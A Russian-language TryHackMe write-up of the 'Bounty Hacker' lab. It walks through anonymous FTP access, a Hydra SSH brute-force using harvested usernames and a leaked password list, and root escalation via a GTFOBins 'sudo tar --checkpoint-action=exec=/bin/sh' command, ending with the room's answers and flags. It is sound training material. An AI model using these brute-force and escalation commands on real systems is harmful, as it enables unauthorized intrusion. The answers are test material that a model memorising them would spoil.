# 💻 Bounty Hacker - TryHackMe Writeup
## 📋 Информация о машине
- **Название:** Bounty Hacker
- **Платформа:** TryHackMe
- **Уровень сложности:** Easy
- **Дата прохождения:** 25 декабря 2026
- **Цель:** Получить доступ к системе через анонимный FTP и брутфорс SSH, повысить привилегии до root через sudo tar
## 🔍 Разведка (Reconnaissance)

### 1. Подключение к сети

Подключаемся к VPN TryHackMe. В логе OpenVPN виден успешный обмен ключами и получение адреса `192.168.152.89` (`Initialization Sequence Completed`).

![Nmap Scan](img/2.png)

### 2. Сканирование портов

Запускаем Nmap по цели `10.49.188.110`. Открыто три сервиса:
- 21/tcp — vsFTPd 3.0.5 (FTP)
- 22/tcp — OpenSSH (SSH)
- 80/tcp — HTTP (веб-страница)

**Ответ на вопрос комнаты:**
- **Find open ports on the machine** — No answer needed
![Nmap Scan](img/1.png)
### 3. Анализ веб-страницы

Открываем `http://10.49.188.110/`. На странице — диалог персонажей:

```
Spike: "...Oh look you're finally up. It's about time, 3 more minutes and you were going out with the garbage."
Ed: "I'm Ed. You should have access to the device they are talking about on your computer. Edward and Ein will be on the main deck if you need us!"
Faye: "...hmph.."
```

Отсюда берём имена персонажей (Spike, Ed, Faye) — они пригодятся как список логинов для брутфорса.

![Nmap Scan](img/3.png)
## 🔎 Перечисление (Enumeration)

### 4. Анонимный доступ к FTP

Подключаемся к FTP и входим под `anonymous`:

```
ftp 10.49.188.110
```

Сервер отвечает `220 (vsFTPd 3.0.5)` и `230 Login successful` — анонимный вход разрешён.

Пытаемся получить расширенный листинг командой `ls -la`, но сервер возвращает `550 Permission denied`. Обычный листинг при этом всё равно отдаётся и показывает два файла: `locks.txt` (418 байт) и `task.txt` (68 байт).

![Nmap Scan](img/4.png)

### 5. Чтение task.txt

Скачиваем и читаем `task.txt`:

```
ftp> get task.txt
cat task.txt
```

Содержимое:

```
1.) Protect Vicious.
2.) Plan for Red Eye pickup on the moon.
-lin
```

Автор списка задач — lin.

**Ответ на вопрос комнаты:**
- **Who wrote the task list?** `lin`

![Nmap Scan](img/5.png)

### 6. Чтение locks.txt

Скачиваем `locks.txt` и смотрим содержимое:

```
ftp> get locks.txt
cat locks.txt
```

Это набор строк, похожих на варианты паролей организации «Red Dragon Syndicate» — например, `RedDr4gonSynd1cat3`, `rEddrAGON`, `R3dDrag0nSynd1c4te`, `4L1mi6H71StHeB357` и десятки других. Файл пригодится как wordlist для брутфорса.

![Nmap Scan](img/6.png)

Сервис, который мы будем брутфорсить найденными паролями — **SSH** (порт 22).

**Ответ на вопрос комнаты:**
- **What service can you bruteforce with the text file found?** `SSH`
### 7. Подготовка списка пользователей

Имена пользователей берём из диалога на главной странице (Spike, Ed, Faye) и добавляем очевидные варианты. Создаём в nano файл `users.txt`:

```
jet
spike
ed
faye
vicious
lin
```

![Nmap Scan](img/7.png)

## 🚪 Первоначальный доступ (Initial Access)

### 8. Брутфорс SSH через Hydra

Запускаем Hydra с перебором логинов из `users.txt` и паролей из `locks.txt`:

```
hydra -L users.txt -P locks.txt 10.49.188.110 ssh -t 4
```

Гидра находит валидную пару:

```
[22][ssh] host: 10.49.188.110   login: lin   password: RedDr4gonSynd1cat3
```

![Nmap Scan](img/8.png)

**Ответ на вопрос комнаты:**
- **What is the users password?** `RedDr4gonSynd1cat3`

### 9. Вход по SSH

Подключаемся под пользователем `lin`:

```
ssh lin@10.49.188.110
```

Подтверждаем неизвестный отпечаток ED25519 (`yes`), вводим пароль `RedDr4gonSynd1cat3`. Получаем оболочку Ubuntu 20.04.6 LTS. В домашней папке `~/Desktop` сразу лежит `user.txt`:

```
ls
cat user.txt
```

Флаг user: **THM{CR1M3_SyNd1C4T3}**

![Nmap Scan](img/12.png)
## ⬆️ Повышение привилегий (Privilege Escalation)

### 10. Проверка прав sudo

Смотрим, что может запускать `lin` через sudo:

```
sudo -l
```

Вывод:

```
User lin may run the following commands on ip-10-49-188-110:
    (root) /bin/tar
```

Пользователь может запускать `/bin/tar` от имени root. Это вектор повышения.

![Nmap Scan](img/9.png)

### 11. Эксплуатация tar через GTFOBins

Открываем страницу GTFOBins для `tar` (раздел Shell) и берём payload для запуска шелла через `--checkpoint-action`:

```
sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

Получаем root-шелл. Проверяем:

```
# id
uid=0(root) gid=0(root) groups=0(root)
```

### 12. Чтение флагов

Переходим в домашнюю директорию root и читаем `root.txt`:

```
cd ~
ls
cat root.txt
```

Флаг root: **THM{80UN7Y_h4cK3r}**

![Nmap Scan](img/10.png)

![Nmap Scan](img/11.png)

**Ответы на вопросы комнаты:**
- **user.txt** — `THM{CR1M3_SyNd1C4T3}`
- **root.txt** — `THM{80UN7Y_h4cK3r}`
## 🏁 Заключение

Bounty Hacker — это цепочка из трёх классических ошибок конфигурации Linux-сервера, выстроенных в одну линию.

Цепочка атаки:

1. Nmap показывает три сервиса: FTP, SSH и HTTP
2. На веб-странице (порт 80) в диалоге персонажей — имена Spike, Ed, Faye, которые пойдут в wordlist логинов
3. Анонимный вход в FTP отдаёт два файла: список задач и wordlist паролей
4. Автор task.txt — Lin
5. Hydra перебирает SSH парами «логин + пароль» и находит `lin`
6. `sudo -l` показывает, что `lin` может запускать `/bin/tar` от root
7. Payload из GTFOBins превращает `tar` в root-шелл

Ключевые ошибки:

- Разрешён анонимный FTP, в котором лежат чувствительные файлы (в том числе потенциальные пароли)
- Слабый пароль пользователя `lin`, присутствующий в wordlist
- `sudo`-правило на `/bin/tar` — tar умеет выполнять произвольные команды через `--checkpoint-action`, что напрямую даёт root

### 📚 Ключевые навыки:

- **Web Reconnaissance**: чтение интерфейса как источника имён пользователей
- **FTP Enumeration**: поиск открытых анонимных шар и чтение файлов
- **Wordlist Building**: сбор логинов из веб-интерфейса и паролей из найденного файла
- **Hydra Brute-Force**: перебор SSH по словарям `-L`/`-P`
- **Sudo Misconfiguration**: чтение `sudo -l` и поиск опасных правил
- **GTFOBins**: эксплуатация `tar` для получения шелла
